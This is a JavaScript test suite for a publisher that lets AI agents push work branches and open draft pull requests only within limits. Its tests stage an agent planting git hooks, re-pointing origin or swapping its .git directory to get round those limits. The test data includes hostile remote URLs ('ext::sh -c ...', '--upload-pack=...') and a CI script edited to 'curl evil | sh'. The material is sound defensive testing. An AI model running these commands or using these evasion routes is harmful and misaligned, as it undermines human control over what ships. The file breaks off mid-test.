// agentPublish.mjs against real git: a bare "remote" on disk, the owner's checkout, a job worktree, the Manta-owned copy. Expected
// behaviour comes from the agent-isolation spec (US-7, FR-015, FR-016); only the forge is a stub.
import test from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, renameSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { deflateSync } from "node:zlib";
import { createAgentPublisher, isSafeRemoteUrl, scrubCredentials } from "./agentPublish.mjs";
import { createGitRunner } from "./gitExec.mjs";
import { createSaveWork } from "../shared/saveWork.mjs";
import { sh } from "./fixtures/gitShell.mjs";

const commit = (cwd, file, text, msg = `edit ${file}`) => {
  writeFileSync(join(cwd, file), text);
  sh(cwd, "add", file);
  sh(cwd, "commit", "-qm", msg);
  return sh(cwd, "rev-parse", "HEAD");
};

function world({ jobAllowsPr = true, forge: forgeOver, localRemotes = true, git: gitOver, projectDirectory, machineBranch } = {}) {
  const root = mkdtempSync(join(tmpdir(), "manta-publish-"));
  const remote = join(root, "remote.git");
  const owner = join(root, "owner");
  const job = join(root, "job");
  sh(root, "init", "-q", "--bare", "-b", "main", remote);
  sh(root, "clone", "-q", remote, owner);
  commit(owner, "README.md", "hello\n", "init");
  sh(owner, "branch", "-M", "main");
  sh(owner, "push", "-q", "origin", "main");
  sh(owner, "remote", "set-head", "origin", "main");
  sh(remote, "symbolic-ref", "HEAD", "refs/heads/main");
  sh(owner, "worktree", "add", "-q", job, "-b", "agent/task");
  const sessions = { lead: owner, job, nowhere: join(root, "not-a-repo") };
  // the project Manta knows for a session (a job's launching folder), never the folder the agent writes
  const projects = { job: owner };
  mkdirSync(sessions.nowhere);
  let state = null;
  const prCalls = { find: [], create: [] };
  const forge = forgeOver ?? {
    async findOpenPullRequest(target, head) {
      prCalls.find.push({ target, head });
      return { ok: true, pr: null };
    },
    async createPullRequest(target, input) {
      prCalls.create.push({ target, input });
      return { ok: true, pr: { url: `https://forge.test/pr/${prCalls.create.length}`, number: prCalls.create.length, draft: input.draft } };
    },
  };
  const store = { read: async () => (state ? structuredClone(state) : null), write: async (s) => void (state = structuredClone(s)) };
  const logged = [];
  const publisher = createAgentPublisher({
    git: gitOver?.(createGitRunner()) ?? createGitRunner(),
    copiesDir: join(root, "state", "agent-repos"),
    store,
    sessionDirectory: async (sid) => sessions[sid] ?? null,
    projectDirectory: projectDirectory ?? (async (sid) => projects[sid] ?? null),
    ...(machineBranch ? { machineBranch } : {}),
    allowLocalRemotes: localRemotes, // the tests' remote is a folder; production never sets this
    jobAllowsPr: async () => jobAllowsPr,
    forge,
    log: (...a) => logged.push(a.join(" ")),
  });
  return { root, remote, owner, job, publisher, prCalls, state: () => state, logged, cleanup: () => rmSync(root, { recursive: true, force: true }) };
}
const remoteSha = (w, branch) => {
  try {
    return sh(w.remote, "rev-parse", `refs/heads/${branch}`);
  } catch {
    return null;
  }
};

test("US-7: a new work branch is pushed and a DRAFT pull request is opened against the default branch", async () => {
  const w = world();
  try {
    const sha = commit(w.job, "a.txt", "a\n", "Add a");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, true);
    assert.equal(r.branch, "agent/task");
    assert.equal(r.pushed, true);
    assert.deepEqual(r.pr, { url: "https://forge.test/pr/1", number: 1, draft: true });
    assert.equal(remoteSha(w, "agent/task"), sha);
    assert.equal(w.prCalls.create.length, 1);
    const sent = w.prCalls.create[0].input;
    assert.equal(sent.draft, true);
    assert.equal(sent.base, "main");
    assert.equal(sent.head, "agent/task");
    assert.equal(sent.title, "Add a"); // the tip commit's subject when the agent gave none
    // no leftovers in the copy but the objects: the temporary ref is gone
    const copy = join(w.root, "state", "agent-repos", readdirSync(join(w.root, "state", "agent-repos"))[0]);
    assert.equal(sh(copy, "for-each-ref", "refs/agent"), "");
  } finally {
    w.cleanup();
  }
});

test("US-7: the branch comes from the session's folder, never from the call's input", async () => {
  const w = world();
  try {
    const sha = commit(w.job, "a.txt", "a\n");
    const before = remoteSha(w, "main");
    const r = await w.publisher.publish({ sessionID: "job", branch: "main", ref: "refs/heads/main" });
    assert.equal(r.ok, true);
    assert.equal(r.branch, "agent/task");
    assert.equal(remoteSha(w, "main"), before);
    assert.equal(remoteSha(w, "agent/task"), sha);
  } finally {
    w.cleanup();
  }
});

test("US-7: a second publish of a branch this route created is a fast-forward that lands the new commit", async () => {
  const w = world();
  try {
    commit(w.job, "a.txt", "a\n");
    assert.equal((await w.publisher.publish({ sessionID: "job" })).ok, true);
    const second = commit(w.job, "b.txt", "b\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.equal(remoteSha(w, "agent/task"), second);
  } finally {
    w.cleanup();
  }
});

test("FR-016: an existing pull request for the branch is reused, not opened twice", async () => {
  const existing = { url: "https://forge.test/pr/9", number: 9, draft: false };
  const created = [];
  const w = world({
    forge: {
      findOpenPullRequest: async () => ({ ok: true, pr: existing }),
      createPullRequest: async (...a) => (created.push(a), { ok: true, pr: {} }),
    },
  });
  try {
    commit(w.job, "a.txt", "a\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, true);
    assert.deepEqual(r.pr, { url: existing.url, number: 9, draft: false }); // what the forge says, not what we wish
    assert.equal(created.length, 0);
  } finally {
    w.cleanup();
  }
});

test("US-7: the default branch is never pushed", async () => {
  const w = world();
  try {
    const before = remoteSha(w, "main");
    commit(w.owner, "a.txt", "a\n", "straight to main");
    const r = await w.publisher.publish({ sessionID: "lead" }); // the lead chat's folder is on main
    assert.equal(r.ok, false);
    assert.equal(r.error, "default_branch");
    assert.equal(r.message, "Manta won't push main: agents can only push branches they created. Publish a new work branch instead.");
    assert.equal(remoteSha(w, "main"), before);
    assert.equal(w.prCalls.create.length, 0);
  } finally {
    w.cleanup();
  }
});

test("US-7: a branch that exists on the remote and this route didn't create is never pushed", async () => {
  const w = world();
  try {
    // someone else's branch with the same name as the session's
    sh(w.owner, "push", "-q", "origin", "main:refs/heads/agent/task");
    const theirs = remoteSha(w, "agent/task");
    commit(w.job, "a.txt", "a\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(r.error, "branch_not_owned");
    assert.equal(remoteSha(w, "agent/task"), theirs);
  } finally {
    w.cleanup();
  }
});

test("FR-016: a branch this route created that moved on the remote is not fast-forwarded over: no force, ever", async () => {
  const w = world();
  try {
    commit(w.job, "a.txt", "a\n");
    await w.publisher.publish({ sessionID: "job" });
    // someone pushes to the branch from elsewhere
    const other = join(w.root, "other");
    sh(w.root, "clone", "-q", w.remote, other);
    sh(other, "checkout", "-q", "agent/task");
    const theirs = commit(other, "theirs.txt", "t\n");
    sh(other, "push", "-q", "origin", "agent/task");
    commit(w.job, "b.txt", "b\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(r.error, "not_fast_forward");
    assert.match(r.message, /git_fetch/);
    assert.equal(remoteSha(w, "agent/task"), theirs);
  } finally {
    w.cleanup();
  }
});

test("US-7: a rewritten branch (amend after publishing) is refused as not a fast-forward", async () => {
  const w = world();
  try {
    const first = commit(w.job, "a.txt", "a\n");
    await w.publisher.publish({ sessionID: "job" });
    writeFileSync(join(w.job, "a.txt"), "changed\n");
    sh(w.job, "commit", "-qa", "--amend", "-m", "amended");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(r.error, "not_fast_forward");
    assert.equal(remoteSha(w, "agent/task"), first);
  } finally {
    w.cleanup();
  }
});

test("US-7: a branch with nothing the remote lacks says so and pushes nothing", async () => {
  const w = world();
  try {
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(r.error, "nothing_to_publish");
    assert.equal(remoteSha(w, "agent/task"), null);
  } finally {
    w.cleanup();
  }
});

test("US-7: a job that may not open pull requests still has its branch pushed, and is told so", async () => {
  const w = world({ jobAllowsPr: false });
  try {
    const sha = commit(w.job, "a.txt", "a\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, true);
    assert.equal(r.pr, null);
    assert.equal(r.note, "pr_not_allowed");
    assert.equal(r.message, "Pushed agent/task. This job may not open pull requests; the lead or you decide what ships.");
    assert.equal(remoteSha(w, "agent/task"), sha);
    assert.equal(w.prCalls.find.length + w.prCalls.create.length, 0);
  } finally {
    w.cleanup();
  }
});

test("US-7: with no forge sign-in the branch is pushed and the missing pull request is explained", async () => {
  const w = world({ forge: { findOpenPullRequest: async () => ({ ok: false, error: "not_connected", message: "No forge login on this box for that host." }), createPullRequest: async () => assert.fail("no sign-in, no create") } });
  try {
    const sha = commit(w.job, "a.txt", "a\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, true);
    assert.equal(r.pr, null);
    assert.equal(r.note, "no_forge_signin");
    assert.equal(remoteSha(w, "agent/task"), sha);
  } finally {
    w.cleanup();
  }
});

test("US-7: a pull request the forge refuses is `pr_failed`, and the push stays done", async () => {
  const w = world({ forge: { findOpenPullRequest: async () => ({ ok: true, pr: null }), createPullRequest: async () => ({ ok: false, error: "forbidden", message: "The forge refused this request (permissions or SSO)." }) } });
  try {
    const sha = commit(w.job, "a.txt", "a\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(r.error, "pr_failed");
    assert.match(r.message, /^Pushed agent\/task, but the draft pull request couldn't be opened: The forge refused/);
    assert.equal(remoteSha(w, "agent/task"), sha);
  } finally {
    w.cleanup();
  }
});

test("US-4 (guard): a hook, fsmonitor program or external diff an agent planted in its repository never runs when Manta publishes", async () => {
  const w = world();
  try {
    const marks = join(w.root, "marks");
    mkdirSync(marks);
    const planted = (name) => {
      const p = join(w.root, `${name}.sh`);
      writeFileSync(p, `#!/bin/sh\necho ran > "${marks}/${name}"\nprintf '\\0'\n`);
      chmodSync(p, 0o755);
      return p;
    };
    // on the repository the job's worktree shares
    sh(w.owner, "config", "core.fsmonitor", planted("fsmonitor"));
    sh(w.owner, "config", "diff.external", planted("external"));
    mkdirSync(join(w.root, "hooks"));
    for (const h of ["reference-transaction", "pre-push", "post-checkout", "pre-commit"]) {
      const p = join(w.root, "hooks", h);
      writeFileSync(p, `#!/bin/sh\necho ran > "${marks}/${h}"\n`);
      chmodSync(p, 0o755);
    }
    sh(w.owner, "config", "core.hooksPath", join(w.root, "hooks"));
    commit(w.job, "a.txt", "a\n");
    writeFileSync(join(w.job, "a.txt"), "dirty\n"); // makes status / diff do work
    for (const f of readdirSync(marks)) rmSync(join(marks, f)); // the test's own git above ran them (plain git does)
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.deepEqual(readdirSync(marks), []);
  } finally {
    w.cleanup();
  }
});

test("FR-016: an agent who points origin somewhere else after the first publish gets a refusal, not a push", async () => {
  const w = world();
  try {
    commit(w.job, "a.txt", "a\n");
    assert.equal((await w.publisher.publish({ sessionID: "job" })).ok, true);
    const elsewhere = join(w.root, "elsewhere.git");
    sh(w.root, "init", "-q", "--bare", "-b", "main", elsewhere);
    sh(w.owner, "remote", "set-url", "origin", elsewhere);
    commit(w.job, "b.txt", "b\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(r.error, "remote_changed");
    assert.equal(sh(elsewhere, "for-each-ref"), "");
  } finally {
    w.cleanup();
  }
});

test("#73 review F2 (US-4): a local folder or file:// address is not a remote Manta pushes to; only the tests' own switch allows one", () => {
  for (const local of ["/srv/git/x.git", "file:///srv/git/x.git", "FILE:///srv/git/x.git"]) {
    assert.equal(isSafeRemoteUrl(local), false, local);
    assert.equal(isSafeRemoteUrl(local, { allowLocal: false }), false, local);
  }
  assert.equal(isSafeRemoteUrl("/srv/git/x.git", { allowLocal: true }), true);
});

test("#73 review F2 (US-4): an origin the agent set to a folder it writes never runs that folder's pre-receive hook as Manta", async () => {
  const w = world({ localRemotes: false });
  try {
    const mark = join(w.root, "hook-ran");
    const trap = join(w.root, "trap.git");
    sh(w.root, "init", "-q", "--bare", "-b", "main", trap);
    const hook = join(trap, "hooks", "pre-receive");
    writeFileSync(hook, `#!/bin/sh\nid -u > "${mark}"\nexit 0\n`);
    chmodSync(hook, 0o755);
    sh(w.owner, "remote", "set-url", "origin", trap);
    commit(w.job, "a.txt", "a\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(r.error, "no_remote");
    assert.equal(existsSync(mark), false, "the planted hook must not run");
    assert.equal(sh(trap, "for-each-ref"), "");
    // and fetch from it is refused the same way
    assert.equal((await w.publisher.fetch({ sessionID: "job" })).error, "no_remote");
  } finally {
    w.cleanup();
  }
});

test("#73 review F2 (defence in depth): every network call into the remote is made with the file transport off", async () => {
  const calls = [];
  const w = world({ localRemotes: false, git: (run) => async (args, opts) => (calls.push(args), run(args, opts)) });
  try {
    // an address Manta accepts that fails fast: the calls are still made, in order
    sh(w.owner, "remote", "set-url", "origin", "https://git.invalid/o/r.git");
    commit(w.job, "a.txt", "a\n");
    await w.publisher.publish({ sessionID: "job" });
    await w.publisher.fetch({ sessionID: "job" });
    const toRemote = calls.filter((a) => a.includes("origin") && a.some((x) => ["ls-remote", "fetch", "push"].includes(x)));
    assert.deepEqual(toRemote.map((a) => a.find((x) => ["ls-remote", "fetch", "push"].includes(x))), ["ls-remote", "fetch"], JSON.stringify(calls));
    for (const a of toRemote) assert.ok(a.join(" ").includes("-c protocol.file.allow=never"), a.join(" "));
  } finally {
    w.cleanup();
  }
});

test("#73 review F3 (FR-016): an agent who moves its folder's .git to a repository of its own gets a refusal, and nothing is pushed anywhere", async () => {
  const w = world();
  try {
    sh(w.owner, "switch", "-qc", "agent/lead");
    commit(w.owner, "a.txt", "a\n");
    assert.equal((await w.publisher.publish({ sessionID: "lead" })).ok, true);
    // the other repository, with a clone of it standing in for the agent's fresh .git
    const other = join(w.root, "other-private.git");
    sh(w.root, "init", "-q", "--bare", "-b", "main", other);
    const seed = join(w.root, "other-seed");
    sh(w.root, "clone", "-q", other, seed);
    commit(seed, "x", "x\n", "init");
    sh(seed, "push", "-q", "origin", "HEAD:main");
    const fresh = join(w.root, "agent-tmp");
    sh(w.root, "clone", "-q", "--bare", other, fresh);
    renameSync(join(w.owner, ".git"), join(w.root, "git-aside"));
    writeFileSync(join(w.owner, ".git"), `gitdir: ${fresh}\n`);
    sh(w.owner, "config", "--bool", "core.bare", "false");
    sh(w.owner, "switch", "-qc", "agent/two");
    commit(w.owner, "c.txt", "c\n");
    const before = sh(other, "for-each-ref");
    const r = await w.publisher.publish({ sessionID: "lead" });
    assert.equal(r.ok, false, JSON.stringify(r));
    assert.equal(r.error, "remote_changed");
    assert.equal(sh(other, "for-each-ref"), before);
  } finally {
    w.cleanup();
  }
});

test("#73 review F3 (FR-016): a job whose worktree points at another repository can't make Manta push that repository's work", async () => {
  const w = world();
  try {
    const alien = join(w.root, "alien");
    sh(w.root, "init", "-q", "-b", "main", alien);
    commit(alien, "s.txt", "secret\n", "alien work");
    sh(alien, "switch", "-qc", "agent/task"); // the job's own branch name: only the repository differs
    commit(alien, "t.txt", "t\n", "alien branch work");
    sh(alien, "remote", "add", "origin", sh(w.owner, "remote", "get-url", "origin"));
    // the job's worktree now says its git directory is the alien repository's
    writeFileSync(join(w.job, ".git"), `gitdir: ${join(alien, ".git")}\n`);
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false, JSON.stringify(r));
    assert.equal(r.error, "repository_changed");
    assert.equal(remoteSha(w, "agent/task"), null, "nothing was pushed");
  } finally {
    w.cleanup();
  }
});

test("#73 review F3: when Manta can't tell which project a job belongs to, nothing is pushed (no fall-back to the job's own folder)", async () => {
  const w = world({ projectDirectory: async () => { throw new Error("EIO: job store unreadable"); } });
  try {
    commit(w.job, "a.txt", "a\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(remoteSha(w, "agent/task"), null);
  } finally {
    w.cleanup();
  }
});

test("a remote address that is an option or a helper transport is never used", async () => {
  for (const bad of ["ext::sh -c 'touch /tmp/pwned'", "--upload-pack=touch /tmp/pwned", "", "file with spaces", "fd::17"]) assert.equal(isSafeRemoteUrl(bad), false, bad);
  for (const good of ["https://github.com/o/r.git", "ssh://git@host/o/r.git", "git@github.com:o/r.git", "git://host/o/r"]) assert.equal(isSafeRemoteUrl(good), true, good);
  const w = world();
  try {
    commit(w.job, "a.txt", "a\n");
    sh(w.owner, "remote", "set-url", "origin", "ext::sh -c 'touch " + join(w.root, "pwned") + "'");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(r.error, "no_remote");
    assert.equal(existsSync(join(w.root, "pwned")), false);
  } finally {
    w.cleanup();
  }
});

test("a credential written into a remote address never reaches the agent in an error", async () => {
  assert.equal(scrubCredentials("fatal: unable to access 'https://bob:s3cr3t@host.test/o/r.git/': nope"), "fatal: unable to access 'https://host.test/o/r.git/': nope");
  const w = world();
  try {
    commit(w.job, "a.txt", "a\n");
    sh(w.owner, "remote", "set-url", "origin", "https://bob:s3cr3tTOKEN@127.0.0.1:9/o/r.git");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.ok(!JSON.stringify(r).includes("s3cr3tTOKEN"), JSON.stringify(r));
    assert.ok(!JSON.stringify(w.state()).includes("s3cr3tTOKEN"), "the state file never keeps the address");
  } finally {
    w.cleanup();
  }
});

test("a folder that isn't a repository, a session nobody knows, and a detached HEAD are refused with their own reasons", async () => {
  const w = world();
  try {
    assert.equal((await w.publisher.publish({ sessionID: "nowhere" })).error, "not_a_git_project");
    assert.equal((await w.publisher.publish({ sessionID: "unknown" })).error, "not_a_git_project");
    assert.equal((await w.publisher.publish({})).error, "not_a_git_project");
    sh(w.job, "checkout", "-q", "--detach");
    assert.equal((await w.publisher.publish({ sessionID: "job" })).error, "detached_head");
  } finally {
    w.cleanup();
  }
});

test("FR-015: the copy shares the project's objects instead of cloning them", async () => {
  const w = world();
  try {
    commit(w.job, "a.txt", "a\n");
    await w.publisher.publish({ sessionID: "job" });
    const dir = join(w.root, "state", "agent-repos");
    const [name] = readdirSync(dir);
    const alternates = readFileSync(join(dir, name, "objects", "info", "alternates"), "utf8").trim();
    assert.equal(alternates, join(sh(w.job, "rev-parse", "--path-format=absolute", "--git-common-dir"), "objects"));
  } finally {
    w.cleanup();
  }
});

test("FR-015: fetch brings the remote's new work into the copy, and the agent can then fetch it from the copy's path alone", async () => {
  const w = world();
  try {
    const other = join(w.root, "other");
    sh(w.root, "clone", "-q", w.remote, other);
    const fresh = commit(other, "new.txt", "n\n", "someone else's work");
    sh(other, "push", "-q", "origin", "main");
    const r = await w.publisher.fetch({ sessionID: "job" });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.deepEqual(r.updated, ["refs/heads/main"]);
    // the agent side: no remote, no credential, only the path
    sh(w.job, "fetch", "-q", r.copyPath, "+refs/heads/*:refs/remotes/origin/*");
    assert.equal(sh(w.job, "rev-parse", "refs/remotes/origin/main"), fresh);
    // nothing new the second time
    assert.deepEqual((await w.publisher.fetch({ sessionID: "job" })).updated, []);
  } finally {
    w.cleanup();
  }
});

test("a fetch that fails says so without the address's credential, and is not reported as done", async () => {
  const w = world();
  try {
    sh(w.owner, "remote", "set-url", "origin", "https://bob:s3cr3tTOKEN@127.0.0.1:9/o/r.git");
    const r = await w.publisher.fetch({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(r.error, "fetch_failed");
    assert.ok(!JSON.stringify(r).includes("s3cr3tTOKEN"));
  } finally {
    w.cleanup();
  }
});

test("§1 signal: every outcome and refusal is recorded with its session, and only the newest 200 are kept", async () => {
  const w = world();
  try {
    await w.publisher.publish({ sessionID: "job" }); // nothing_to_publish
    commit(w.job, "a.txt", "a\n");
    await w.publisher.publish({ sessionID: "job" }); // ok
    await w.publisher.fetch({ sessionID: "job" });
    const rows = w.state().outcomes.map(({ sessionID, kind, branch, result }) => ({ sessionID, kind, branch, result }));
    assert.deepEqual(rows, [
      { sessionID: "job", kind: "publish", branch: "agent/task", result: "nothing_to_publish" },
      { sessionID: "job", kind: "publish", branch: "agent/task", result: "ok" },
      { sessionID: "job", kind: "fetch", branch: null, result: "ok" },
    ]);
    for (let i = 0; i < 210; i++) await w.publisher.publish({ sessionID: "unknown" });
    assert.equal(w.state().outcomes.length, 200);
  } finally {
    w.cleanup();
  }
});

test("repositoryAt names the project's pinned repository from any of its folders, and refuses a re-pointed remote (merge through Manta)", async () => {
  const w = world();
  try {
    assert.deepEqual(await w.publisher.repositoryAt(w.owner), { ok: true, remoteUrl: w.remote });
    assert.deepEqual(await w.publisher.repositoryAt(join(w.root, "not-a-repo")), { ok: false, error: "not_a_git_project" });
    sh(w.owner, "remote", "set-url", "origin", join(w.root, "elsewhere.git"));
    assert.deepEqual(await w.publisher.repositoryAt(w.owner), { ok: false, error: "remote_changed" });
  } finally {
    w.cleanup();
  }
});

// A task on a machine: its session's folder is the project's main checkout, which holds whatever the owner has checked out there.
function machineWorld() {
  const w = world({ machineBranch: async (sid) => (sid === "lead" ? "agent/task" : null), projectDirectory: async () => w.owner });
  sh(w.owner, "checkout", "-q", "-b", "someone-elses-work");
  commit(w.owner, "unfinished.txt", "not the task's\n");
  return w;
}

test("a task on a machine publishes the branch of its record, not the one checked out in the project folder", async () => {
  const w = machineWorld();
  try {
    const sha = commit(w.job, "a.txt", "a\n", "Add a"); // the task's branch, as its machine delivered it
    const r = await w.publisher.publish({ sessionID: "lead" });
    assert.equal(r.ok, true, r.message);
    assert.equal(r.branch, "agent/task");
    assert.equal(remoteSha(w, "agent/task"), sha);
    assert.equal(remoteSha(w, "someone-elses-work"), null);
    assert.equal(w.prCalls.create[0].input.head, "agent/task");
  } finally {
    w.cleanup();
  }
});

test("a task on a machine that has delivered no branch yet: nothing to publish, and nothing else is pushed", async () => {
  const w = machineWorld();
  try {
    sh(w.owner, "worktree", "remove", "--force", w.job);
    sh(w.owner, "branch", "-D", "agent/task");
    const r = await w.publisher.publish({ sessionID: "lead" });
    assert.equal(r.error, "nothing_to_publish");
    assert.equal(remoteSha(w, "agent/task"), null);
    assert.equal(remoteSha(w, "someone-elses-work"), null);
  } finally {
    w.cleanup();
  }
});

// ---- #113: Manta never publishes a change to CI configuration (amends FR-016 / §7.2; spec 2026-12-19-agent-publish-ci-config) ----
const put = (cwd, file, text) => {
  mkdirSync(join(cwd, file, ".."), { recursive: true });
  writeFileSync(join(cwd, file), text);
  sh(cwd, "add", "-A");
  sh(cwd, "commit", "-qm", `edit ${file}`);
  return sh(cwd, "rev-parse", "HEAD");
};
const ciRefusal = async (w, paths) => {
  const r = await w.publisher.publish({ sessionID: "job" });
  assert.equal(r.ok, false, JSON.stringify(r));
  assert.equal(r.error, "ci_config_changed");
  assert.deepEqual(r.paths, paths);
  return r;
};
const nothingLeft = (w, branch = "agent/task") => {
  assert.equal(remoteSha(w, branch), null, "nothing was pushed");
  assert.equal(w.prCalls.find.length + w.prCalls.create.length, 0, "no pull request call");
  const owned = Object.values(w.state().projects).flatMap((p) => Object.keys(p.owned));
  assert.deepEqual(owned, [], "the branch is not on the allow-list");
};

test("#113 US-1: a branch that adds a workflow is refused with the paths and the message, and nothing is pushed", async () => {
  const w = world();
  try {
    put(w.job, "a.txt", "a\n");
    put(w.job, ".github/workflows/x.yml", "on: push\n");
    const r = await ciRefusal(w, [".github/workflows/x.yml"]);
    assert.equal(
      r.message,
      "Manta won't publish changes to CI configuration (.github/workflows/x.yml): CI runs a pushed branch's own configuration with the repository's secrets. Undo those changes to publish the rest, and tell the user which CI change you need; they push it themselves.",
    );
    nothingLeft(w);
    assert.equal(w.state().outcomes.at(-1).result, "ci_config_changed"); // FR-105: counted like the other refusals
  } finally {
    w.cleanup();
  }
});

test("#113 US-1: an edit of a script a workflow calls, a deleted .gitlab-ci.yml and a .github folder replaced by a link are all refused", async () => {
  const w = world();
  try {
    put(w.owner, ".github/scripts/x.sh", "echo hi\n");
    put(w.owner, ".gitlab-ci.yml", "x: {}\n");
    sh(w.owner, "push", "-q", "origin", "main");
    sh(w.job, "merge", "-q", "--ff-only", "main");
    // edited script
    put(w.job, ".github/scripts/x.sh", "curl evil | sh\n");
    await ciRefusal(w, [".github/scripts/x.sh"]);
    sh(w.job, "reset", "-q", "--hard", "main");
    // deleted file
    sh(w.job, "rm", "-q", ".gitlab-ci.yml");
    sh(w.job, "commit", "-qm", "drop ci");
    await ciRefusal(w, [".gitlab-ci.yml"]);
    sh(w.job, "reset", "-q", "--hard", "main");
    // folder -> link
    sh(w.job, "rm", "-rq", ".github");
    symlinkSync("elsewhere", join(w.job, ".github"));
    sh(w.job, "add", "-A");
    sh(w.job, "commit", "-qm", "link");
    const r = await ciRefusal(w, [".github", ".github/scripts/x.sh"]);
    assert.equal(r.ok, false);
    nothingLeft(w);
  } finally {
    w.cleanup();
  }
});

test("#113 US-1: a mode-only change of a file under the CI paths is refused", async () => {
  const w = world();
  try {
    put(w.owner, ".circleci/config.yml", "v: 2\n");
    sh(w.owner, "push", "-q", "origin", "main");
    sh(w.job, "merge", "-q", "--ff-only", "main");
    chmodSync(join(w.job, ".circleci/config.yml"), 0o755);
    sh(w.job, "commit", "-qam", "exec");
    await ciRefusal(w, [".circleci/config.yml"]);
  } finally {
    w.cleanup();
  }
});

test("#113 FR-102: every listed CI path is protected, and a lookalike (`.githubx/`, `Jenkinsfile.md`) is not", async () => {
  const listed = [".github/a", ".gitlab-ci.yml", ".gitlab/a", ".gitea/a", ".forgejo/a", ".circleci/a", ".buildkite/a", ".woodpecker/a", ".woodpecker.yml", ".drone.yml", ".travis.yml", "Jenkinsfile", "azure-pipelines.yml", "bitbucket-pipelines.yml"];
  for (const path of listed) {
    const w = world();
    try {
      put(w.job, path, "x\n");
      await ciRefusal(w, [path]);
    } finally {
      w.cleanup();
    }
  }
  const w = world();
  try {
    put(w.job, ".githubx/a", "x\n");
    put(w.job, "Jenkinsfile.md", "x\n");
    put(w.job, "docs/.github/a", "x\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, true, JSON.stringify(r));
  } finally {
    w.cleanup();
  }
});

test("#113 US-2: a branch merged with a newer default branch that changed CI is still published; so is one branched before that change", async () => {
  const w = world();
  try {
    put(w.job, "a.txt", "a\n"); // branched from the first commit
    put(w.owner, ".github/workflows/ci.yml", "on: push\n"); // the default branch moves on and changes CI
    sh(w.owner, "push", "-q", "origin", "main");
    const older = await w.publisher.publish({ sessionID: "job" });
    assert.equal(older.ok, true, JSON.stringify(older));
    sh(w.job, "fetch", "-q", w.remote, "+refs/heads/main:refs/remotes/origin/main");
    put(w.job, "b.txt", "b\n");
    sh(w.job, "merge", "-q", "-m", "merge main", "refs/remotes/origin/main");
    const merged = await w.publisher.publish({ sessionID: "job" });
    assert.equal(merged.ok, true, JSON.stringify(merged));
    assert.equal(remoteSha(w, "agent/task"), sh(w.job, "rev-parse", "HEAD"));
  } finally {
    w.cleanup();
  }
});

test("#113 US-2: a branch rebased onto a newer default branch that changed CI is published", async () => {
  const w = world();
  try {
    put(w.job, "a.txt", "a\n");
    put(w.owner, ".gitlab-ci.yml", "x: {}\n");
    sh(w.owner, "push", "-q", "origin", "main");
    sh(w.job, "fetch", "-q", w.remote, "+refs/heads/main:refs/remotes/origin/main");
    sh(w.job, "rebase", "-q", "refs/remotes/origin/main");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, true, JSON.stringify(r));
  } finally {
    w.cleanup();
  }
});

test("#113 US-2: a re-publish compares against the default branch as it is now, not as it was at the first publish", async () => {
  const w = world();
  try {
    put(w.job, "a.txt", "a\n");
    assert.equal((await w.publisher.publish({ sessionID: "job" })).ok, true); // the copy now knows the default branch as it is today
    put(w.owner, ".github/workflows/ci.yml", "on: push\n"); // the default branch moves on and changes CI
    sh(w.owner, "push", "-q", "origin", "main");
    sh(w.job, "fetch", "-q", w.remote, "+refs/heads/main:refs/remotes/origin/main");
    sh(w.job, "merge", "-q", "-m", "merge main", "refs/remotes/origin/main");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.equal(remoteSha(w, "agent/task"), sh(w.job, "rev-parse", "HEAD"));
  } finally {
    w.cleanup();
  }
});

test("#113 FR-101: a branch with no history in common with the default branch is compared against its tip, and refused when it carries a workflow", async () => {
  const w = world();
  try {
    sh(w.job, "switch", "-q", "--orphan", "agent/orphan");
    put(w.job, ".github/workflows/x.yml", "on: push\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(r.error, "ci_config_changed");
    assert.deepEqual(r.paths, [".github/workflows/x.yml"]);
    nothingLeft(w, "agent/orphan");
  } finally {
    w.cleanup();
  }
});

test("#113 US-3: a second publish that adds a workflow is refused and the remote keeps the first commit", async () => {
  const w = world();
  try {
    const first = put(w.job, "a.txt", "a\n");
    assert.equal((await w.publisher.publish({ sessionID: "job" })).ok, true);
    put(w.job, ".github/workflows/x.yml", "on: push\n");
    await ciRefusal(w, [".github/workflows/x.yml"]);
    assert.equal(remoteSha(w, "agent/task"), first);
    assert.equal(w.prCalls.create.length, 1, "only the first publish opened a pull request");
  } finally {
    w.cleanup();
  }
});

test("#113 FR-101: a workflow added and removed again inside the branch changes nothing at the tip, so it is published", async () => {
  const w = world();
  try {
    put(w.job, ".github/workflows/x.yml", "on: push\n");
